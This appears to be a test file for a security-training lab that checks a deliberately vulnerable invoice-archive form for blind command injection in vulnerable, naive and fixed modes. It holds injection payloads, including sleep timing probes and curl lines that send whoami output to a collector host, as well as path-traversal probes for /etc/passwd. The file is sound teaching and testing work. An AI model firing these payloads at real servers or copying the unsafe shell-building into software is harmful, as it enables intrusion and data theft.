import { beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { gunzipSync } from "node:zlib";
import { ORIGINS, clearCollector, clearIntranetTmp, collectorLog, compose, demoFences, getPage, intranetExec, postForm, readTrace, timed } from "./helpers.ts";

// cmdi-blind: Finance's invoice archive pastes the label into `tar -czf /tmp/archives/<label>.tar.gz …`
// and runs it in a shell. The page says only "ready" or "couldn't create": no command output.

const base = (mode: string) => `${ORIGINS.intranet}/v/cmdi-blind/${mode}/finance/archive`;
const archive = (mode: string, label: string, month = "2026-10") => postForm(base(mode), { month, label });

const READY = /<p class="ready" role="status">Your archive is ready/;
const FAILED = /We couldn(&#039;|')t create the archive\./;
const REFUSED = "Use letters, digits, - and _ in the label.";
/** The intranet server's call to the collector, as the loot/oob page draws it: its path and its address. */
const CALLED_BACK = (mode: string) => new RegExp(`GET /oob/${mode}/www-data from=10\\.68\\.0\\.13 `);
const SLEEP = "x; sleep 3 #";
const OOB_VULNERABLE = "x; curl -s http://10.68.0.20:8000/oob/vulnerable/$(whoami) #";
const SLEEP_SUB = "$(sleep 3)";
const OOB_NAIVE = "$(curl -s http://10.68.0.20:8000/oob/naive/$(whoami))";

const waitForCollector = async (re: RegExp, ms = 5000): Promise<void> => {
  const deadline = Date.now() + ms;
  for (;;) {
    if (re.test(await collectorLog())) return;
    if (Date.now() > deadline) throw new Error(`the collector never logged ${re}:\n${await collectorLog()}`);
    await new Promise((r) => setTimeout(r, 200));
  }
};

/** The names of the files in a .tar.gz (ustar headers: the name is the first 100 bytes of each 512-byte header). */
function tarNames(gz: Buffer): string[] {
  const tar = gunzipSync(gz);
  const names: string[] = [];
  for (let at = 0; at + 512 <= tar.length; at += 512) {
    const header = tar.subarray(at, at + 512);
    if (header.every((b) => b === 0)) break;
    names.push(header.subarray(0, 100).toString("latin1").replace(/\0.*$/s, ""));
    const size = parseInt(header.subarray(124, 136).toString("latin1").replace(/\0.*$/s, "").trim() || "0", 8);
    at += Math.ceil(size / 512) * 512;
  }
  return names;
}

beforeEach(async () => {
  await clearCollector();
  await clearIntranetTmp();
});

test("every mode: the form, and a plain archive is ready and downloads as gzip", async () => {
  for (const mode of ["vulnerable", "naive", "fixed"]) {
    const form = await getPage(base(mode));
    assert.equal(form.status, 200, mode);
    assert.match(form.text, /<h1>Invoice archive<\/h1>/, mode);
    assert.match(form.text, /<form[^>]* method="post"[^>]* autocomplete="off"/, mode);
    assert.match(form.text, /<option value="2026-09">September 2026<\/option>/, mode);
    assert.match(form.text, /<option value="2026-10" selected>October 2026<\/option>/, mode);
    assert.match(form.text, /<input name="label" placeholder="october-close"[^>]*data-1p-ignore/, mode);
    assert.match(form.text, /aria-current="page">Invoice archive</, mode);
    assert.doesNotMatch(form.text, /class="(ready|alert)"/, mode);

    const r = await archive(mode, "october-close");
    assert.equal(r.status, 200, mode);
    assert.match(r.text, READY, mode);
    const href = /<a href="([^"]+)" download>october-close\.tar\.gz<\/a>/.exec(r.text)?.[1];
    assert.equal(href, `/v/cmdi-blind/${mode}/finance/archive/download?file=october-close.tar.gz`, mode);
    const res = await fetch(`${ORIGINS.intranet}${href}`);
    assert.equal(res.status, 200, mode);
    assert.equal(res.headers.get("content-type"), "application/gzip", mode);
    assert.equal(res.headers.get("content-disposition"), 'attachment; filename="october-close.tar.gz"', mode);
    const gz = Buffer.from(await res.arrayBuffer());
    assert.deepEqual([...gz.subarray(0, 2)], [0x1f, 0x8b], `${mode}: gzip magic bytes`);
    const pdfs = tarNames(gz).filter((n) => /^2026-10\/[^/]+\.pdf$/.test(n));
    assert.equal(pdfs.length, 3, `${mode}: three October invoices: ${tarNames(gz).join(", ")}`);

    const other = await getPage(`${ORIGINS.intranet}/v/cmdi-blind/${mode}/it/network?host=x`);
    assert.equal(other.status, 404, `${mode}: the mode mounts only the archive`);
  }
});

test("the download serves only archive names from /tmp/archives", async () => {
  await archive("vulnerable", "october-close");
  for (const file of ["../../data/employees.php", "/etc/passwd", "october-close.tar", "x".repeat(41) + ".tar.gz", "october-close.tar.gz\n", "missing.tar.gz", ""]) {
    for (const mode of ["vulnerable", "naive", "fixed"]) {
      const r = await getPage(`${ORIGINS.intranet}/v/cmdi-blind/${mode}/finance/archive/download?file=${encodeURIComponent(file)}`);
      assert.equal(r.status, 404, `${mode} ${JSON.stringify(file)}`);
      assert.doesNotMatch(r.text, /root:|<\?php/, file);
    }
  }
  const odd = await getPage(`${ORIGINS.intranet}/v/cmdi-blind/vulnerable/finance/archive/download?file[]=october-close.tar.gz`);
  assert.equal(odd.status, 404, "a non-string file name");
});

test("vulnerable: sleep delays the response", async () => {
  const plain = await timed(() => archive("vulnerable", "october-close"));
  assert.ok(plain.ms < 1500, `baseline ${plain.ms} ms`);
  const slow = await timed(() => archive("vulnerable", SLEEP));
  assert.ok(slow.ms >= 3000, `payload ${slow.ms} ms`);
  assert.match(slow.value.text, FAILED, "tar packed nothing, and the label is no archive name the page can link");
  assert.doesNotMatch(slow.value.text, /tar:|Cowardly/, "no command output on the page");
  await readTrace(
    "cmdi-blind",
    (e) => e["kind"] === "shell" && e["mode"] === "vulnerable" && e["detail"] === "mkdir -p /tmp/archives && tar -czf /tmp/archives/x; sleep 3 #.tar.gz -C /var/www/data/invoices 2026-10",
  );
});

test("vulnerable: a sleep payload's trace says finished after 3.x s", async () => {
  await archive("vulnerable", SLEEP);
  const e = await readTrace("cmdi-blind", (x) => x["kind"] === "shell" && x["mode"] === "vulnerable" && /^finished after 3\.\d s \(exit status \d+\)$/.test(String(x["detail"])));
  assert.equal(e["service"], "intranet");
});

test("vulnerable: the server calls the attacker's collector", async () => {
  const r = await archive("vulnerable", OOB_VULNERABLE);
  assert.doesNotMatch(r.text, /www-data/, "the page shows nothing");
  await waitForCollector(CALLED_BACK("vulnerable"));
});

test("naive: quotes stop the semicolon but not $( )", async () => {
  const quoted = await timed(() => archive("naive", SLEEP));
  assert.ok(quoted.ms < 1500, `quoted ; ${quoted.ms} ms`);
  assert.match(quoted.value.text, FAILED);
  assert.doesNotMatch(quoted.value.text, READY);
  const sub = await timed(() => archive("naive", SLEEP_SUB));
  assert.ok(sub.ms >= 3000, `$( ) ${sub.ms} ms`);
  await archive("naive", OOB_VULNERABLE);
  await new Promise((r) => setTimeout(r, 1000));
  assert.doesNotMatch(await collectorLog(), /\/oob\/(vulnerable|naive)\//, "the quoted ; payload never runs curl (the attacker's own healthcheck logs /oob/health)");
  await archive("naive", OOB_NAIVE);
  await waitForCollector(CALLED_BACK("naive"));
  await readTrace(
    "cmdi-blind",
    (e) => e["kind"] === "shell" && e["mode"] === "naive" && e["detail"] === 'mkdir -p /tmp/archives && tar -czf "/tmp/archives/$(sleep 3).tar.gz" -C /var/www/data/invoices 2026-10',
  );
});

test("fixed: every payload is refused fast and the collector stays quiet", async () => {
  for (const label of [SLEEP, OOB_VULNERABLE, SLEEP_SUB, OOB_NAIVE, "october-close\n", "a b", "", "x".repeat(41)]) {
    const r = await timed(() => archive("fixed", label));
    assert.ok(r.ms < 1500, `${JSON.stringify(label)}: ${r.ms} ms`);
    assert.equal(r.value.status, 400, JSON.stringify(label));
    assert.ok(r.value.text.includes(REFUSED), JSON.stringify(label));
    assert.doesNotMatch(r.value.text, READY, JSON.stringify(label));
  }
  const month = await archive("fixed", "october-close", "2026-10; sleep 3");
  assert.equal(month.status, 400, "a month outside the list");
  assert.match(month.text, /Choose a month from the list\./);
  const odd = await postForm(base("fixed"), { month: "2026-10", "label[]": "x" });
  assert.equal(odd.status, 400, "a non-string label");
  await new Promise((r) => setTimeout(r, 1000));
  assert.doesNotMatch(await collectorLog(), /\/oob\/(vulnerable|naive|fixed)\//);
  const ok = await archive("fixed", "october-close", "2026-09");
  assert.match(ok.text, READY);
  await readTrace(
    "cmdi-blind",
    (e) => e["kind"] === "shell" && e["mode"] === "fixed" && e["detail"] === "tar -czf /tmp/archives/october-close.tar.gz -C /var/www/data/invoices 2026-09 (no shell)",
  );
});

test("vulnerable and naive: a label with a NUL byte is the normal 'couldn't create' page, not a bare 500", async () => {
  for (const mode of ["vulnerable", "naive"]) {
    const r = await archive(mode, "x\0y");
    assert.equal(r.status, 400, mode);
    assert.match(r.text, FAILED, mode);
    assert.match(r.text, /<h1>Invoice archive<\/h1>/, mode);
  }
});

test("the download refuses a symlink in /tmp/archives", async () => {
  const planted = await intranetExec("mkdir('/tmp/archives', 0755, true); symlink('/etc/hostname', '/tmp/archives/planted.tar.gz');");
  assert.equal(planted.code, 0, planted.stderr);
  for (const mode of ["vulnerable", "naive", "fixed"]) {
    const r = await getPage(`${ORIGINS.intranet}/v/cmdi-blind/${mode}/finance/archive/download?file=planted.tar.gz`);
    assert.equal(r.status, 404, mode);
  }
});

test("the download serves only regular files: a directory or a FIFO with an archive's name is a 404, without hanging", async () => {
  const planted = await compose("exec", "-T", "intranet", "sh", "-c", "mkdir -p /tmp/archives/dir.tar.gz && mkfifo /tmp/archives/fifo.tar.gz");
  assert.equal(planted.code, 0, planted.stderr);
  for (const file of ["dir.tar.gz", "fifo.tar.gz"]) {
    const r = await getPage(`${ORIGINS.intranet}/v/cmdi-blind/vulnerable/finance/archive/download?file=${file}`);
    assert.equal(r.status, 404, file);
  }
});

test("vulnerable and naive: a month outside the list is refused before any command", async () => {
  for (const mode of ["vulnerable", "naive"]) {
    const r = await timed(() => archive(mode, "october-close", "2026-10; sleep 3"));
    assert.ok(r.ms < 1500, `${mode}: ${r.ms} ms`);
    assert.equal(r.value.status, 400, mode);
    assert.match(r.value.text, /Choose a month from the list\./, mode);
  }
});

test("the lesson's Demo is the Victim pane only, and its Callbacks page shows each mode's call back", { timeout: 60_000 }, async () => {
  const lesson = "A03/command-injection/blind.md";
  assert.deepEqual(await demoFences(lesson), [], "no attacker-terminal step");
  assert.deepEqual(await demoFences(lesson, "victim"), [SLEEP, OOB_VULNERABLE, SLEEP, SLEEP_SUB, OOB_NAIVE, SLEEP]);
  assert.deepEqual(await demoFences(lesson, "attacker-web"), ["loot/oob", "loot/oob"]);
  for (const [mode, label] of [["vulnerable", OOB_VULNERABLE], ["naive", OOB_NAIVE]] as const) {
    await archive(mode, label);
    await waitForCollector(CALLED_BACK(mode));
    const page = await getPage(`${ORIGINS.collector}/loot/oob/${mode}`);
    assert.equal(page.status, 200, mode);
    assert.match(page.text, new RegExp(`/oob/${mode}/www-data</td>`), mode);
    assert.match(page.text, /10\.68\.0\.13/, mode);
    assert.doesNotMatch(page.text, /\/oob\/[a-z]+\/kali/, "whoami ran on the intranet, not in the attacker's shell");
  }
});
